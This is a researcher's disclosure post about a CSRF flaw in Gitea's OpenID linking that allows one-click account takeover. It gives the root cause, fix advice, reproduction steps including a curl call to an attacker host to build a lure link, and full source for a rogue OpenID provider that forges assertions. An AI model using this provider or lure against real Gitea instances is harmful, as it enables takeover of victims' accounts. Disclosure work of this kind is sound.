---
title: "Gitea OpenID account takeover via CSRF"
date: 2026-12-27
description: "My report on one-click account takeover on OpenID-enabled gitea instances that occurred due to a CSRF"
tags: ["web2"]
---

## Overview

General:

- Affected software: gitea
- Fixed in commit: <https://github.com/go-gitea/gitea/commit/f270534e8396cd2dfbee6cdac4c3018a5878386c>
- Reported first in this GHSA: <https://github.com/go-gitea/gitea/security/advisories/GHSA-mf69-7pqq-86vx>
- I reported it in GHSA-jqh2-h226-3rwj, which was closed as duplicate
- CVE: CVE-2026-104627
- CVSS v3: `CVSS 8.1`, `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N` (from my GHSA)
- Impact: account takeover
- Mitigation: update or disable OpenID

Prerequisites:

- OpenID is enabled server-side
- Victim needs to click the link supplied by an attacker for an attacker to be able to sign in as victim

## About

I reported this on Aug 28 2026, this was marked as a duplicate as it was reported previously by another researcher.
This post contains the contents of my report.

## Report

### Summary

If OpenID is enabled in Gitea, then an unauthenticated attacker can attach their own OpenID link to a victim's account if the victim clicks an attacker-supplied URI. This will allow an attacker to immediately sign in as a victim.

Tested on 1.22.6, 1.23.8, 1.24.6, 1.25.2, 1.26.4, 1.27.2.

### Details

The vulnerability is under `routers/web/user/setting/security/openid.go`.
It happens because gitea does not ensure that OpenID flow it is completing was initialized by the user it is completing it against.

This allows an attacker to run an OpenID flow against their own OpenID provider, set `return_to` URI to the victim's settings URI, capture the assertion URI and then present this URI to a victim.

Gitea currently does not require assertion URI to include any state parameter that is bound to the victim's session and that indicates that this assertion URI presented to the victim was obtained within the victim-initiated interactive OpenID flow.

The OpenID URI is added to user's profile using a GET request, so gitea CSRF protection does not impact this and the victim only needs to click the link.

In order to fix this, you should verify that the OpenID flow was initialized from user's browser, before doing `AddUserOpenID(ctx, oid)` (appending an OpenID link to user profile).
You can do this by storing a random value into user's session and then appending it to `redirectTo` in `OpenIDPost()`. Then you should check in `settingsOpenIDVerify` that the value returned in assertion matches the one you have in the user's session and stop before calling `AddUserOpenID` if they don't match.

### PoC

Steps to reproduce:

Victim side:
1) Spin up a fresh Gitea instance in Docker and register an admin account.
2) Enable OpenID and restart the instance:

```bash
docker exec gitea-test sh -c 'printf "\n[openid]\nENABLE_OPENID_SIGNIN = true\nENABLE_OPENID_SIGNUP = true\n" >> /data/gitea/conf/app.ini'
docker restart gitea-test
```

3) Sign in to admin account normally

Attacker side:
1) Setup a **remote** server

Note that if you are testing this with a local OpenID server, then the following should be present in gitea app.ini (this is not a prerequisite for a remote attacker server, it just allows for local testing as it disables gitea SSRF protection):

```conf
[security]
ALLOWED_HOST_LIST = *
```

2) Launch an OpenID script on a remote server

```bash
OP_BASE_URL=http://SERVER_IP:8088 PORT=8088 python3 /opt/op.py
```
(`op.py` sources are attached at the end of the report)

3) get the lure URI from your own server with return_to parameter pointing to a gitea instance (in my case, localhost)

```bash
curl "http://SERVER_IP:8088/forge?return_to=http://localhost:3006/user/settings/security&user=attacker"
```

4) The previous step should output a link, you need to make the gitea-authenticated victim click this link before nonce expires

5) After victim clicks the link, go to Gitea instance and login via OpenID using URI http://SERVER_IP:8088/id/attacker


### Impact

This is CSRF (CWE-352).
Any signed-in user who opens an attacker link is affected. The attacker doesn't need an account.
After victim clicks a link, attacker can immediately take over an account.

#### op.py

```py
#!/usr/bin/env python3
import os
import secrets
import sys
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlencode, urlparse

BASE = os.environ.get("OP_BASE_URL", "http://127.0.0.1:8088")
OP_ENDPOINT = BASE + "/op"
NS = "http://specs.openid.net/auth/2.0"

SIGNED = "op_endpoint,claimed_id,identity,return_to,response_nonce,assoc_handle,ns,mode"


def nonce():
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()) + secrets.token_hex(8)


def assertion_url(return_to, user):
    ident = f"{BASE}/id/{user}"
    params = {
        "openid.ns": NS,
        "openid.mode": "id_res",
        "openid.op_endpoint": OP_ENDPOINT,
        "openid.claimed_id": ident,
        "openid.identity": ident,
        "openid.return_to": return_to,
        "openid.response_nonce": nonce(),
        "openid.assoc_handle": "assoc-1",
        "openid.signed": SIGNED,
        "openid.sig": "YAYVUPZpmh1kgRoazELv2xpDBEKpjiHNCk3YJ9bKJic=",
    }
    sep = "&" if urlparse(return_to).query else "?"
    return return_to + sep + urlencode(params)


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        sys.stderr.write("OP %s - %s\n" % (self.address_string(), fmt % args))
        sys.stderr.flush()

    def _send(self, code, body, ctype="text/plain; charset=utf-8", extra=None):
        body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        u = urlparse(self.path)
        q = {k: v[0] for k, v in parse_qs(u.query).items()}

        if u.path.startswith("/id/"):
            user = u.path[4:]
            html = (
                "<html><head>"
                f'<link rel="openid2.provider" href="{OP_ENDPOINT}">'
                "</head><body>identity of " + user + "</body></html>"
            )
            self._send(200, html, "text/html; charset=utf-8")
            return

        if u.path == "/op":
            if q.get("openid.mode") in ("checkid_setup", "checkid_immediate"):
                rt = q.get("openid.return_to", "")
                user = q.get("op.user", "attacker")
                self._send(302, "", extra={"Location": assertion_url(rt, user)})
                return
            self._send(400, "unsupported mode\n")
            return

        if u.path == "/forge":
            rt = q.get("return_to")
            if not rt:
                self._send(400, "need ?return_to=\n")
                return
            self._send(200, assertion_url(rt, q.get("user", "attacker")) + "\n")
            return

        self._send(404, "not found\n")

    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n).decode()
        q = {k: v[0] for k, v in parse_qs(body).items()}
        if urlparse(self.path).path == "/op" and q.get("openid.mode") == "check_authentication":
            sys.stderr.write(
                "OP check_authentication for nonce=%s identity=%s -> is_valid:true\n"
                % (q.get("openid.response_nonce"), q.get("openid.identity"))
            )
            sys.stderr.flush()
            self._send(200, f"ns:{NS}\nis_valid:true\n")
            return
        self._send(400, "bad request\n")


if __name__ == "__main__":
    port = int(os.environ.get("PORT", "8080"))
    sys.stderr.write(f"OP listening on :{port} base={BASE}\n")
    sys.stderr.flush()
    ThreadingHTTPServer(("0.0.0.0", port), Handler).serve_forever()
```
